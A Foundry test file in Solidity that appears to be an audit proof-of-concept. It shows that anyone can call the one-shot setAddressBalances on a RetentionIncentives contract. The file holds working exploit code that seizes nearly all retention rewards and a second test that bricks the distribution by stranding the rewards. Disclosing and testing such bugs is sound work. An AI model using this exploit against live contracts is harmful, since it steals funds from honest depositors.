// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import "forge-std/Test.sol";
import { RetentionIncentives } from "src/dao/RetentionIncentives.sol";

contract MockToken {
    string public name = "RSUP";
    string public symbol = "RSUP";
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
        totalSupply += amt;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }

    function transferFrom(address f, address t, uint256 a) external returns (bool) {
        if (f != msg.sender) allowance[f][msg.sender] -= a;
        balanceOf[f] -= a;
        balanceOf[t] += a;
        return true;
    }
}

/// Minimal stand-in for the InsurancePool: only balanceOf() is consulted by RetentionIncentives.
contract MockInsurancePool {
    mapping(address => uint256) public balanceOf;

    function setBalance(address a, uint256 v) external {
        balanceOf[a] = v;
    }
}

contract ProofRetentionIncentivesOpenInit is Test {
    address constant CORE = address(0xC0FFEE);
    address constant REGISTRY = address(0xDEAD01);

    address constant ATTACKER = address(0xBADBAD);
    address constant HONEST_1 = address(0xA11CE);
    address constant HONEST_2 = address(0xB0B);

    MockToken rsup;
    MockInsurancePool ip;
    RetentionIncentives ri;

    function setUp() public {
        rsup = new MockToken();
        ip = new MockInsurancePool();
        ri = new RetentionIncentives(CORE, REGISTRY, address(rsup), address(ip));

        // All three accounts are genuine insurance-pool depositors eligible for retention incentives.
        ip.setBalance(ATTACKER, 1_000e18);
        ip.setBalance(HONEST_1, 1_000_000e18);
        ip.setBalance(HONEST_2, 1_000_000e18);
    }

    /// Anyone — not just Core/governance — can call the one-shot `setAddressBalances`
    /// and permanently fix the reward weights. The attacker assigns weight only to
    /// itself, finalizes, and then collects 100% of every future retention reward,
    /// while the real depositors are locked out forever.
    function testAnyoneCanSeizeRetentionDistribution() public {
        assertFalse(ri.isFinalized(), "should start unfinalized");

        address[] memory accts = new address[](1);
        uint256[] memory bals = new uint256[](1);
        accts[0] = ATTACKER;
        bals[0] = 1_000e18; // == attacker's real IP balance, so it never gets clamped down

        // ---- the attack: a random EOA front-runs governance ----
        vm.prank(ATTACKER);
        ri.setAddressBalances(accts, bals);

        assertTrue(ri.isFinalized(), "attacker finalized the distribution");
        assertEq(ri.balanceOf(ATTACKER), 1_000e18);
        assertEq(ri.totalSupply(), 1_000e18, "attacker is the entire supply");

        // Governance (Core) is now permanently locked out of seeding the real balances.
        address[] memory realAccts = new address[](2);
        uint256[] memory realBals = new uint256[](2);
        realAccts[0] = HONEST_1;
        realAccts[1] = HONEST_2;
        realBals[0] = 1_000_000e18;
        realBals[1] = 1_000_000e18;
        vm.prank(CORE);
        vm.expectRevert(bytes("finalized"));
        ri.setAddressBalances(realAccts, realBals);

        assertEq(ri.balanceOf(HONEST_1), 0, "honest depositor has zero weight");
        assertEq(ri.balanceOf(HONEST_2), 0, "honest depositor has zero weight");

        // ---- now stream a real reward epoch through the contract ----
        vm.prank(CORE);
        ri.setRewardHandler(address(this));

        uint256 reward = 100_000e18;
        rsup.mint(address(this), reward);
        rsup.approve(address(ri), reward);
        ri.queueNewRewards(reward);

        vm.warp(block.timestamp + 7 days);

        uint256 attackerEarned = ri.earned(ATTACKER);
        uint256 honest1Earned = ri.earned(HONEST_1);
        uint256 honest2Earned = ri.earned(HONEST_2);

        emit log_named_decimal_uint("attacker earned", attackerEarned, 18);
        emit log_named_decimal_uint("honest_1 earned", honest1Earned, 18);
        emit log_named_decimal_uint("honest_2 earned", honest2Earned, 18);

        // Attacker takes essentially the whole 100k RSUP epoch; honest users get nothing.
        assertEq(honest1Earned, 0, "honest user earns nothing");
        assertEq(honest2Earned, 0, "honest user earns nothing");
        assertGt(attackerEarned, (reward * 99) / 100, "attacker captured >99% of rewards");

        // And the attacker can actually withdraw it.
        uint256 before = rsup.balanceOf(ATTACKER);
        ri.getReward(ATTACKER);
        assertGt(rsup.balanceOf(ATTACKER) - before, (reward * 99) / 100, "funds really leave the contract");
    }

    /// Even with no economic interest, any address can brick the distribution outright
    /// by finalizing with an empty list: totalSupply stays 0, so queued rewards can
    /// never accrue to anybody and are stranded in the contract.
    function testAnyoneCanBrickRetentionDistribution() public {
        address[] memory accts = new address[](0);
        uint256[] memory bals = new uint256[](0);

        vm.prank(ATTACKER);
        ri.setAddressBalances(accts, bals);

        assertTrue(ri.isFinalized());
        assertEq(ri.totalSupply(), 0, "supply permanently zero");

        vm.prank(CORE);
        ri.setRewardHandler(address(this));

        uint256 reward = 100_000e18;
        rsup.mint(address(this), reward);
        rsup.approve(address(ri), reward);
        ri.queueNewRewards(reward);

        vm.warp(block.timestamp + 7 days);

        // Rewards are in the contract but unclaimable by any depositor.
        assertEq(rsup.balanceOf(address(ri)), reward);
        assertEq(ri.earned(HONEST_1), 0);
        assertEq(ri.earned(HONEST_2), 0);
        assertEq(ri.earned(ATTACKER), 0);

        vm.prank(CORE);
        vm.expectRevert(bytes("finalized"));
        ri.setAddressBalances(accts, bals);
    }
}
